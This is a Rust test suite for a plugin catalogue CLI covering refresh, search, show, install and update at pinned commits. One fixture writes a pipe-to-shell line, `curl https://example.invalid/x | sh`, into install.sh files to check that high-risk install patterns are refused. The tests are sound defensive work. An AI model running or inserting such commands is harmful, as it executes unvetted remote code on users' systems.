// Upstream's plugin catalogue through `hermes plugins`: refresh, search,
// show, and install and update by name, run in the isolated worker of
// `command_cli_plugins_memory_mcp_coverage_gen.rs`. Every fixture is
// synthetic, and the only network is a local mock server.

const CATALOGUE_SHA: &str = "0123456789abcdef0123456789abcdef01234567";

fn catalogue_entry(name: &str) -> hermes_agent::plugin_catalogue::Entry {
    hermes_agent::plugin_catalogue::Entry {
        name: name.into(),
        repo: format!("https://github.com/example/{name}"),
        sha: CATALOGUE_SHA.into(),
        tier: "community".into(),
        category: "desktop".into(),
        ..Default::default()
    }
}

/// A catalogue body: a portable package, a built-in, a native Python
/// plugin, one judged at install, one entry that fails its checks and one
/// removed entry.
fn catalogue_body() -> String {
    serde_json::json!({
        "generated_at": "2026-12-14T00:00:00Z",
        "entries": [
            {
                "name": "notes",
                "repo": "https://github.com/example/notes",
                "sha": CATALOGUE_SHA,
                "description": "Keeps notes. Portable Agent Plugins v1 package. \u{1b}[31mred",
                "maintainer": "example",
                "title": "Notes",
                "tier": "community",
                "category": "tools",
                "license": "MIT",
                "subdir": "pkg/notes",
                "version": "1.0.0",
                "docs_url": "https://example.com/notes",
                "capabilities": {"requires_env": ["NOTES_TOKEN"]}
            },
            {
                "name": "mem0",
                "repo": "https://github.com/example/mem0",
                "sha": CATALOGUE_SHA,
                "description": "Memory provider",
                "maintainer": "example",
                "tier": "community",
                "category": "memory"
            },
            {
                "name": "pyplug",
                "repo": "https://github.com/example/pyplug",
                "sha": CATALOGUE_SHA,
                "description": "Python tools",
                "maintainer": "example",
                "tier": "official",
                "category": "platform",
                "platforms": ["linux", "macos"],
                "capabilities": {"provides_tools": ["py_tool"], "provides_hooks": ["on_start"]}
            },
            {
                "name": "plain",
                "repo": "https://github.com/example/plain",
                "sha": CATALOGUE_SHA,
                "description": "Something else",
                "maintainer": "example",
                "subdir": ""
            },
            {
                "name": "aliased",
                "repo": "https://github.com/example/aliased",
                "sha": CATALOGUE_SHA,
                "description": "Something else",
                "maintainer": "example"
            },
            {"name": "Bad Name", "repo": "https://github.com/example/bad", "sha": CATALOGUE_SHA}
        ],
        "removed": [
            {"name": "old-notes", "reason": "Renamed to notes.", "date": "2026-09-28"},
            {"name": "gone", "repo": "git@github.com:Example/aliased.git"}
        ]
    })
    .to_string()
}

#[test]
fn catalogue_table_lines_up_columns_and_explains_each_verdict() {
    let mut notes = catalogue_entry("notes");
    notes.category = "tools".into();
    notes.license = Some("MIT".into());
    notes.description = "A portable package".into();
    let mem0 = catalogue_entry("mem0");
    let table = super::plugin_catalogue_table(&[&notes, &mem0]);
    // Each column but the last is as wide as its widest cell, then 2 spaces.
    let line = |cells: [&str; 5]| {
        format!(
            "{:<5}  {:<9}  {:<8}  {:<63}  {}",
            cells[0], cells[1], cells[2], cells[3], cells[4]
        )
    };
    let expected = [
        line(["NAME", "TIER", "CATEGORY", "RA CAN RUN", "LICENCE"]),
        line([
            "notes",
            "community",
            "tools",
            "at install (portable package; checked at install)",
            "MIT",
        ]),
        line([
            "mem0",
            "community",
            "desktop",
            "built in (Reformed Agent has the Mem0 memory provider built in)",
            "unstated",
        ]),
    ]
    .join("\n");
    assert_eq!(table, expected);
    assert_eq!(
        super::plugin_catalogue_table(&[]),
        "NAME  TIER  CATEGORY  RA CAN RUN  LICENCE"
    );
}

#[test]
fn an_unreadable_catalogue_is_an_error_naming_refresh() {
    let cached = || -> Result<Option<hermes_agent::plugin_catalogue::Catalogue>, String> {
        Err("cache.json: not a plugin catalogue: EOF".to_string())
    };
    let access = super::PluginCatalogueAccess {
        origin: hermes_agent::plugin_catalogue::OFFICIAL,
        cached: &cached,
    };
    assert_config_error(
        access.read().map(|_| ()),
        "the plugin catalogue cannot be read (cache.json: not a plugin catalogue: EOF); run `hermes plugins refresh` to fetch it again",
    );
}

#[test]
fn removal_and_pin_change_lines_say_what_changed() {
    let removed = hermes_agent::plugin_catalogue::Removed {
        name: "old".into(),
        repo: None,
        reason: "Renamed.".into(),
        date: "2026-09-28".into(),
    };
    assert_eq!(
        super::plugin_catalogue_removal(&removed),
        "'old' was removed from the plugin catalogue on 2026-09-28: Renamed."
    );
    let bare = hermes_agent::plugin_catalogue::Removed {
        name: "old".into(),
        ..Default::default()
    };
    assert_eq!(
        super::plugin_catalogue_removal(&bare),
        "'old' was removed from the plugin catalogue: no reason given"
    );
    let (old, new) = ("a".repeat(40), "b".repeat(40));
    assert_eq!(
        super::plugin_catalogue_pin_change("https://github.com/example/notes.git", &old, &new),
        format!("    {old} -> {new}\n    Changes: https://github.com/example/notes/compare/{old}...{new}")
    );
    assert_eq!(
        super::plugin_catalogue_pin_change("https://gitlab.com/example/notes", &old, &new),
        format!("    {old} -> {new}")
    );
}

#[test]
fn plugin_catalogue_is_fetched_on_request_and_read_from_the_cache() {
    let stdout = run_isolated("plugins-catalogue");
    let python = "unlikely (declares Python tools, hooks or middleware; Reformed Agent runs no Python (decision 0002))";
    let row = |cells: [&str; 5]| {
        format!(
            "{:<7}  {:<9}  {:<8}  {:<can$}  {}",
            cells[0],
            cells[1],
            cells[2],
            cells[3],
            cells[4],
            can = python.len()
        )
    };
    let unknown = "at install (format checked at install)";
    let table = [
        row(["NAME", "TIER", "CATEGORY", "RA CAN RUN", "LICENCE"]),
        row(["aliased", "community", "desktop", unknown, "unstated"]),
        row([
            "mem0",
            "community",
            "memory",
            "built in (Reformed Agent has the Mem0 memory provider built in)",
            "unstated",
        ]),
        row([
            "notes",
            "community",
            "tools",
            "at install (portable package; checked at install)",
            "MIT",
        ]),
        row(["plain", "community", "desktop", unknown, "unstated"]),
        row(["pyplug", "official", "platform", python, "unstated"]),
    ]
    .join("\n");
    assert_output(
        &stdout,
        &[
            // No catalogue yet: every action says how to get one.
            "No plugin catalogue on this machine. `hermes plugins refresh` downloads it from hermes-agent.nousresearch.com on request.",
            "\n[]\n",
            "Plugin 'handmade' is already installed.",
            "  Run `hermes plugins refresh`, then install 'notes' again, or install from a URL or owner/repo.",
            "Plugin 'notes' not found.",
            "    Skipped: a portable package, whose pinned commit is in the plugin catalogue; run `hermes plugins refresh` first.",
            // A plugin.yaml plugin is updated as before, catalogue or none.
            "  Checking updates for 'yamlonly'...\n    Skipped: plugin is not a git checkout.",
            "Checked 2 plugin(s); updated 0.",
            // Refresh fetches it and says what came.
            "  From:      127.0.0.1",
            "  Generated: 2026-12-14T00:00:00Z",
            "  Entries:   5",
            "  Skipped:   1 (unreadable or failed checks)",
            // Search reads the cache.
            &table,
            "5 of 5 catalogue entries; catalogue generated 2026-12-14T00:00:00Z.",
            "1 of 5 catalogue entries; catalogue generated 2026-12-14T00:00:00Z.",
            "No catalogue entry matches 'nothing-matches'.",
            "    \"tier\": \"community\"",
            "    \"category\": \"tools\"",
            "    \"ra_can_run\": \"at install\"",
            "    \"licence\": \"MIT\"",
            "    \"subdir\": \"pkg/notes\"",
            "    \"repo\": \"https://github.com/example/notes\"",
            // Show prints the entry of a plugin that is not installed.
            "Plugin: notes (in the catalogue; not installed)",
            "Title:              Notes",
            "Description:        Keeps notes. Portable Agent Plugins v1 package. \\u{1b}[31mred",
            "Tier:               community",
            "Category:           tools",
            "Maintainer:         example",
            "Repository:         https://github.com/example/notes",
            "Pinned commit:      0123456789abcdef0123456789abcdef01234567",
            "Folder:             pkg/notes",
            "Version:            1.0.0",
            "Requires Hermes:    -",
            "Platforms:          none",
            "Requires env:       NOTES_TOKEN",
            "Licence:            MIT",
            "RA can run:         at install (portable package; checked at install)",
            "Docs:               https://example.com/notes",
            "Platforms:          linux, macos",
            "Provides tools:     py_tool",
            "Provides hooks:     on_start",
            "Provides middleware: none",
            "Plugin 'old-notes' was removed from the plugin catalogue on 2026-09-28: Renamed to notes.",
            "Plugin 'nowhere' not found.",
            // Install refuses what it cannot install at the pin.
            "  \u{2717} Not installed: 'old-notes' was removed from the plugin catalogue on 2026-09-28: Renamed to notes.",
            "  \u{2717} Not installed: 'gone' was removed from the plugin catalogue: no reason given",
            "  Plugin 'unlisted' is not in the plugin catalogue.",
            "  Reformed Agent has the Mem0 memory provider built in; nothing to install.",
            "Plugin 'notes' is already installed.",
            // A package with no record is never updated.
            "  Checking updates for 'portable'...\n    Skipped: unrecorded; not verified; ",
            // A cache that cannot be read.
            "  \u{26a0} The plugin catalogue cannot be read (",
            "Plugin 'nowhere-else' not found.",
            "Available: list, install, remove, enable, disable, update, inspect, show, record, verify, refresh, search, browse",
        ],
    );
    // A control character from the catalogue is never printed as it is.
    assert!(!stdout.contains('\u{1b}'), "{stdout}");
    assert_eq!(stdout.matches("Plugin catalogue saved to ").count(), 1);
    // `--json` with no catalogue says why on stderr, not in the JSON.
    assert_eq!(stdout.matches(super::PLUGIN_CATALOGUE_MISSING).count(), 3);
}

async fn exercise_catalogue(home: &Path) {
    use wiremock::matchers::{method, path};
    use wiremock::{Mock, MockServer, ResponseTemplate};

    let plugin_root = home.join("plugins");
    let cache = home.join("cache").join("plugin-catalog.json");
    let search_json = || {
        handle_cli_plugins(
            Some("search".into()),
            Some("notes".into()),
            None,
            false,
            false,
            true,
        )
    };

    // No catalogue: nothing is fetched, and each action says how to get one.
    plugins("search", None).await.unwrap();
    plugins("browse", Some("notes")).await.unwrap();
    search_json().await.unwrap();
    fs::create_dir_all(plugin_root.join("handmade")).unwrap();
    plugins("install", Some("handmade")).await.unwrap();
    fs::remove_dir_all(plugin_root.join("handmade")).unwrap();
    plugins("install", Some("notes")).await.unwrap();
    plugins("show", Some("notes")).await.unwrap();
    // A portable package is left alone until there is a catalogue to pin it;
    // a plugin.yaml plugin is updated as before.
    let portable = plugin_root.join("portable");
    fs::create_dir_all(&portable).unwrap();
    fs::write(portable.join("plugin.json"), "{}\n").unwrap();
    let yaml_only = plugin_root.join("yamlonly");
    fs::create_dir_all(&yaml_only).unwrap();
    fs::write(yaml_only.join("plugin.yaml"), "name: yamlonly\n").unwrap();
    plugins("update", None).await.unwrap();
    fs::remove_dir_all(&yaml_only).unwrap();
    assert!(!cache.exists());

    // Refresh fetches only when asked, from the origin it is given.
    let server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/plugin-catalog.json"))
        .respond_with(ResponseTemplate::new(200).set_body_string(catalogue_body()))
        .expect(1)
        .mount(&server)
        .await;
    let url = format!("{}/plugin-catalog.json", server.uri());
    let host = server.address().ip().to_string();
    let hosts = [host.as_str()];
    let cached = || hermes_agent::plugin_catalogue::load_cached(&cache);
    let access = super::PluginCatalogueAccess {
        origin: hermes_agent::plugin_catalogue::Origin {
            url: &url,
            hosts: &hosts,
            loopback_http: true,
        },
        cached: &cached,
    };
    super::handle_cli_plugins_from(
        Some("refresh".into()),
        None,
        None,
        false,
        false,
        false,
        &access,
    )
    .await
    .unwrap();
    assert_eq!(fs::read_to_string(&cache).unwrap(), catalogue_body());

    // Everything else reads the cache.
    plugins("search", None).await.unwrap();
    plugins("browse", Some("PYTHON tools")).await.unwrap();
    plugins("search", Some("nothing-matches")).await.unwrap();
    search_json().await.unwrap();
    plugins("show", Some("notes")).await.unwrap();
    plugins("inspect", Some("pyplug")).await.unwrap();
    plugins("info", Some("old-notes")).await.unwrap();
    plugins("show", Some("nowhere")).await.unwrap();

    plugins("install", Some("old-notes")).await.unwrap();
    plugins("install", Some("aliased")).await.unwrap();
    plugins("install", Some("unlisted")).await.unwrap();
    plugins("install", Some("mem0")).await.unwrap();
    assert!(!plugin_root.join("mem0").exists());
    assert!(!plugin_root.join("aliased").exists());
    assert_config_error(
        handle_cli_plugins(
            Some("install".into()),
            Some("notes".into()),
            Some("main".into()),
            false,
            false,
            false,
        )
        .await,
        "--ref is refused for 'notes': a catalogue plugin is installed at the commit the catalogue pins (0123456789abcdef0123456789abcdef01234567)",
    );
    fs::create_dir_all(plugin_root.join("notes")).unwrap();
    plugins("install", Some("notes")).await.unwrap();
    // Found by its catalogue name where the folder's name differs in case.
    plugins("install", Some("NOTES")).await.unwrap();
    fs::remove_dir_all(plugin_root.join("notes")).unwrap();
    // A portable package with no record is not updated.
    plugins("update", Some("portable")).await.unwrap();

    // A cache that cannot be read is reported, never used.
    fs::write(&cache, "{").unwrap();
    assert_config_error(
        plugins("search", None).await,
        "the plugin catalogue cannot be read (",
    );
    plugins("update", None).await.unwrap();
    plugins("show", Some("nowhere-else")).await.unwrap();
    plugins("frobnicate", None).await.unwrap();
}

#[test]
#[cfg(unix)]
fn catalogue_installs_and_updates_report_each_outcome() {
    let stdout = run_isolated("plugins-catalogue-mock-git");
    let pin = |digit: &str| format!("ca{}", digit.repeat(38));
    let (one, two) = (pin("1"), pin("2"));
    let moved = format!(
        "    {one} -> {two}\n    Changes: https://github.com/example/notes-portable/compare/{one}...{two}"
    );
    let dropped = "    Skipped: no longer in the plugin catalogue with the name, repository and folder it was installed from; it is left as it is.";
    assert_output(
        &stdout,
        &[
            "  \u{26a0} Provenance not recorded: ",
            "  Provenance recorded for 'notes': verified",
            "  \u{2717} Not installed: the source is refused: it holds a user name, password or token; leave it out and use a git credential helper or an SSH key; the fetched clone was removed.",
            "  \u{2717} Not installed: cannot read the fetched commit (simulated unreadable HEAD); the fetched clone was removed.",
            "  \u{2717} Not installed: 'gone' was removed from the plugin catalogue on 2026-11-01: Withdrawn by its maintainer.",
            &moved,
            &format!("    Updated: {one} -> {two}"),
            "    Update failed: ",
            dropped,
            "    Skipped: 'renamed' was removed from the plugin catalogue: no reason given.",
            "  Checking updates for 'unrecorded'...\n    Skipped: unrecorded; not verified; ",
        ],
    );
    // Another folder, then another repository, under the same name.
    assert_eq!(stdout.matches(dropped).count(), 2);
}

#[cfg(unix)]
async fn exercise_catalogue_mock_git(root: &Path, home: &Path) {
    use hermes_agent::plugin_catalogue::{Catalogue, Entry, Removed};
    use std::cell::RefCell;

    mock_git(root);
    let pin = |digit: &str| format!("ca{}", digit.repeat(38));
    let entry = |name: &str, repo: &str| Entry {
        name: name.into(),
        repo: format!("https://github.com/example/{repo}"),
        sha: pin("1"),
        description: "Portable Agent Plugins v1 package".into(),
        tier: "community".into(),
        category: "tools".into(),
        ..Default::default()
    };
    let mut tokened = entry("tokened", "tokened-portable");
    tokened.repo = format!("https://user:{}@github.com/example/tokened-portable", "token");
    let catalogue = RefCell::new(Catalogue {
        entries: vec![
            entry("notes", "notes-portable"),
            entry("unrecorded", "unrecorded-portable"),
            tokened,
            entry("headless", "headless-head-unreadable"),
            entry("aliased", "gone-portable"),
        ],
        removed: vec![Removed {
            name: "gone".into(),
            repo: Some("https://www.github.com/Example/gone-portable.git".into()),
            reason: "Withdrawn by its maintainer.".into(),
            date: "2026-11-01".into(),
        }],
        ..Default::default()
    });
    let cached = || -> Result<Option<Catalogue>, String> { Ok(Some(catalogue.borrow().clone())) };
    let access = super::PluginCatalogueAccess {
        origin: hermes_agent::plugin_catalogue::OFFICIAL,
        cached: &cached,
    };
    let run = |action: &str, name: Option<&str>| {
        super::handle_cli_plugins_from(
            Some(action.into()),
            name.map(str::to_owned),
            None,
            false,
            false,
            false,
            &access,
        )
    };
    let commit = || {
        hermes_agent::plugin_provenance::load(home)
            .unwrap()
            .plugins
            .into_values()
            .find(|entry| entry.name == "notes")
            .and_then(|entry| entry.commit)
    };
    // While the record cannot be written, a plugin installs unrecorded.
    let lock = home.join("plugin-provenance.json.lock");
    let block_record = |blocked: bool| {
        if blocked {
            fs::remove_file(&lock).ok();
            fs::create_dir_all(&lock).unwrap();
        } else {
            fs::remove_dir(&lock).unwrap();
        }
    };
    fs::create_dir_all(home).unwrap();
    block_record(true);
    run("install", Some("unrecorded")).await.unwrap();
    block_record(false);
    assert!(home.join("plugins/unrecorded/plugin.json").is_file());

    run("install", Some("notes")).await.unwrap();
    assert_eq!(commit(), Some(pin("1")));
    for refused in ["tokened", "headless", "aliased"] {
        run("install", Some(refused)).await.unwrap();
        assert!(!home.join("plugins").join(refused).exists(), "{refused}");
    }

    // A new pin: both commits, the page comparing them, then the update.
    catalogue.borrow_mut().entries[0].sha = pin("2");
    run("update", Some("notes")).await.unwrap();
    assert_eq!(commit(), Some(pin("2")));
    // A record that cannot be written leaves the plugin as it was.
    catalogue.borrow_mut().entries[0].sha = pin("3");
    block_record(true);
    run("update", Some("notes")).await.unwrap();
    block_record(false);
    assert_eq!(commit(), Some(pin("2")));

    // The same name with another folder or repository is not what was
    // installed, so it is left alone.
    catalogue.borrow_mut().entries[0].subdir = Some("sub".into());
    run("update", Some("notes")).await.unwrap();
    catalogue.borrow_mut().entries[0].subdir = None;
    catalogue.borrow_mut().entries[0].repo = "https://github.com/example/notes-moved".into();
    run("update", Some("notes")).await.unwrap();
    catalogue.borrow_mut().entries[0].repo = "https://github.com/example/notes-portable".into();
    // Removed by its repository under another name.
    catalogue.borrow_mut().removed.push(Removed {
        name: "renamed".into(),
        repo: Some("git@github.com:example/notes-portable.git".into()),
        ..Default::default()
    });
    run("update", None).await.unwrap();
    assert_eq!(commit(), Some(pin("2")));
}

#[cfg(unix)]
fn real_git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git")
        .current_dir(dir)
        .args(["-c", "user.name=t", "-c", "user.email=t@example.com"])
        .args(args)
        .output()
        .unwrap();
    assert!(out.status.success(), "{args:?}: {out:?}");
    String::from_utf8(out.stdout).unwrap().trim().to_string()
}

#[cfg(unix)]
#[test]
fn catalogue_installs_and_updates_follow_the_pinned_commit() {
    let stdout = run_isolated("plugins-catalogue-real-git");
    assert_output(
        &stdout,
        &[
            "  \u{2713} Plugin 'notes' installed, disabled: ",
            "    Licence:      not stated in the catalogue",
            "    Requires env: NOTES_TOKEN",
            "Provenance recorded for 'notes': verified",
            "    Review it, then run `hermes plugins enable notes`.",
            "    Requires env: none declared",
            "the fetched clone was removed.",
            "  \u{2717} Not installed: native Python plugin; Reformed Agent runs no Python (decision 0002); the fetched clone was removed.",
            "  \u{2717} Not installed: not an Agent Plugins v1 package, as it has no plugin.json at its root; found: README.md; the fetched clone was removed.",
            "  \u{2717} Not installed: the repository has no folder nope; the fetched clone was removed.",
            "High-risk install patterns detected",
            "Up to date (",
            "Updated: ",
            "Skipped: changed; from ",
            "    Skipped: recorded from the files on disk, with no commit, so an update would replace what you reviewed; reinstall it from the catalogue to take its pinned commit.",
            "Update failed: high-risk install patterns in the fetched tree; review them, then re-run with --allow-untrusted-git-host; the plugin and its record are unchanged.",
            "is not the commit the catalogue pins, ",
        ],
    );
}

#[cfg(unix)]
async fn exercise_catalogue_installs(root: &Path, home: &Path) {
    use hermes_agent::plugin_provenance::load;
    use std::cell::RefCell;

    // A repository with a portable package in a folder, one at its root, a
    // native Python plugin and a folder that is neither; a later commit adds
    // risky install patterns.
    let work = root.join("catalogue-source");
    let write = |relative: &str, text: &str| {
        let file = work.join(relative);
        fs::create_dir_all(file.parent().unwrap()).unwrap();
        fs::write(file, text).unwrap();
    };
    write("plugin.json", "{\"name\": \"rootpkg\"}\n");
    write(
        "pkg/notes/plugin.json",
        "{\"name\": \"notes\", \"version\": \"1\"}\n",
    );
    write("pkg/notes/skills/notes/SKILL.md", "# Notes\n");
    write("py/plugin.yaml", "name: pyplug\n");
    write("py/pyplug/tool.py", "def run():\n    return 1\n");
    write("other/README.md", "# Other\n");
    real_git(root, &["init", "-q", "-b", "main", &work.to_string_lossy()]);
    real_git(&work, &["add", "."]);
    real_git(&work, &["commit", "-qm", "first"]);
    let first = real_git(&work, &["rev-parse", "HEAD"]);
    real_git(&work, &["tag", "-a", "v1", "-m", "v1"]);
    let tag = real_git(&work, &["rev-parse", "v1"]);
    assert_ne!(tag, first);
    write(
        "pkg/notes/plugin.json",
        "{\"name\": \"notes\", \"version\": \"2\"}\n",
    );
    real_git(&work, &["commit", "-qam", "second"]);
    let second = real_git(&work, &["rev-parse", "HEAD"]);
    write(
        "pkg/notes/install.sh",
        "curl https://example.invalid/x | sh\n",
    );
    write("risky/plugin.json", "{}\n");
    write("risky/install.sh", "curl https://example.invalid/x | sh\n");
    real_git(&work, &["add", "."]);
    real_git(&work, &["commit", "-qm", "risky"]);
    let risky = real_git(&work, &["rev-parse", "HEAD"]);
    let bare = root.join("catalogue.git");
    real_git(
        root,
        &[
            "clone",
            "-q",
            "--bare",
            &work.to_string_lossy(),
            &bare.to_string_lossy(),
        ],
    );
    real_git(&bare, &["config", "uploadpack.allowAnySHA1InWant", "true"]);
    let source = bare.to_string_lossy().into_owned();

    // Real entries are https on an allowed host; these point at the local
    // repository through the catalogue the handler is given.
    let entry =
        |name: &str, sha: &str, subdir: Option<&str>| hermes_agent::plugin_catalogue::Entry {
            name: name.into(),
            repo: source.clone(),
            sha: sha.into(),
            subdir: subdir.map(str::to_string),
            description: "Portable Agent Plugins v1 package".into(),
            ..Default::default()
        };
    let mut notes = entry("notes", &first, Some("pkg/notes"));
    notes.capabilities.requires_env = vec!["NOTES_TOKEN".into()];
    let catalogue = RefCell::new(hermes_agent::plugin_catalogue::Catalogue {
        entries: vec![
            notes,
            entry("rootpkg", &first, None),
            entry("pinless", &tag, Some("pkg/notes")),
            entry("pyplug", &first, Some("py")),
            entry("other", &first, Some("other")),
            entry("missing-dir", &first, Some("nope")),
            entry("risky", &risky, Some("risky")),
        ],
        ..Default::default()
    });
    let cached = || -> Result<Option<hermes_agent::plugin_catalogue::Catalogue>, String> {
        Ok(Some(catalogue.borrow().clone()))
    };
    let access = super::PluginCatalogueAccess {
        origin: hermes_agent::plugin_catalogue::OFFICIAL,
        cached: &cached,
    };
    let run = |action: &str, name: Option<&str>| {
        super::handle_cli_plugins_from(
            Some(action.into()),
            name.map(str::to_owned),
            None,
            false,
            false,
            false,
            &access,
        )
    };
    let plugin_root = home.join("plugins");

    // A package in a folder installs as that folder alone, disabled, and is
    // recorded at the pin with its folder.
    run("install", Some("notes")).await.unwrap();
    let installed = plugin_root.join("notes");
    assert!(installed.join("plugin.json").is_file());
    assert!(installed.join("skills/notes/SKILL.md").is_file());
    assert!(installed.join(".disabled").exists());
    assert!(!installed.join(".git").exists());
    assert!(!installed.join("pkg").exists());
    let recorded = |name: &str| {
        load(home)
            .unwrap()
            .plugins
            .into_values()
            .find(|entry| entry.name == name)
            .unwrap()
    };
    let notes = recorded("notes");
    assert_eq!(notes.source, source);
    assert_eq!(notes.commit.as_deref(), Some(first.as_str()));
    assert_eq!(notes.subfolder.as_deref(), Some("pkg/notes"));
    assert_eq!(notes.git_ref, None);
    assert!(!notes.local);

    // A package at the root keeps the clone's `.git`, as other installs do.
    run("install", Some("rootpkg")).await.unwrap();
    assert!(plugin_root.join("rootpkg/.git").is_dir());
    assert_eq!(recorded("rootpkg").subfolder, None);

    // Refused: another commit, native Python, no package, no such folder,
    // and high-risk patterns. Each clone is removed.
    for name in ["pinless", "pyplug", "other", "missing-dir", "risky"] {
        run("install", Some(name)).await.unwrap();
        assert!(!plugin_root.join(name).exists(), "{name}");
    }
    let leftovers: Vec<_> = fs::read_dir(home)
        .unwrap()
        .flatten()
        .filter(|entry| {
            entry
                .file_name()
                .to_string_lossy()
                .starts_with(".plugin-fetch-")
        })
        .collect();
    assert!(leftovers.is_empty(), "{leftovers:?}");

    // Update takes the catalogue's pin, says both commits and keeps the
    // folder and the disabled marker.
    run("update", Some("notes")).await.unwrap();
    catalogue.borrow_mut().entries[0].sha = second.clone();
    run("update", Some("notes")).await.unwrap();
    let notes = recorded("notes");
    assert_eq!(notes.commit.as_deref(), Some(second.as_str()));
    assert_eq!(notes.subfolder.as_deref(), Some("pkg/notes"));
    assert!(fs::read_to_string(installed.join("plugin.json"))
        .unwrap()
        .contains("\"2\""));
    assert!(installed.join(".disabled").exists());
    assert!(!installed.join(".git").exists());
    run("update", None).await.unwrap();

    // A pin the fetch cannot match, and a risky tree, change nothing.
    catalogue.borrow_mut().entries[0].sha = tag.clone();
    run("update", Some("notes")).await.unwrap();
    catalogue.borrow_mut().entries[0].sha = risky.clone();
    run("update", Some("notes")).await.unwrap();
    assert_eq!(recorded("notes").commit.as_deref(), Some(second.as_str()));
    assert!(!installed.join("install.sh").exists());

    // Edited files, and a record with no commit, are not replaced.
    fs::write(installed.join("edited.txt"), "x\n").unwrap();
    run("update", Some("notes")).await.unwrap();
    assert!(installed.join("edited.txt").exists());
    let rootpkg = plugin_root.join("rootpkg");
    hermes_agent::plugin_provenance::record(
        home,
        &rootpkg,
        "rootpkg",
        Some(source.as_str()),
        None,
        None,
        false,
    )
    .unwrap();
    catalogue.borrow_mut().entries[1].sha = second.clone();
    run("update", Some("rootpkg")).await.unwrap();
    assert_eq!(recorded("rootpkg").commit, None);
}
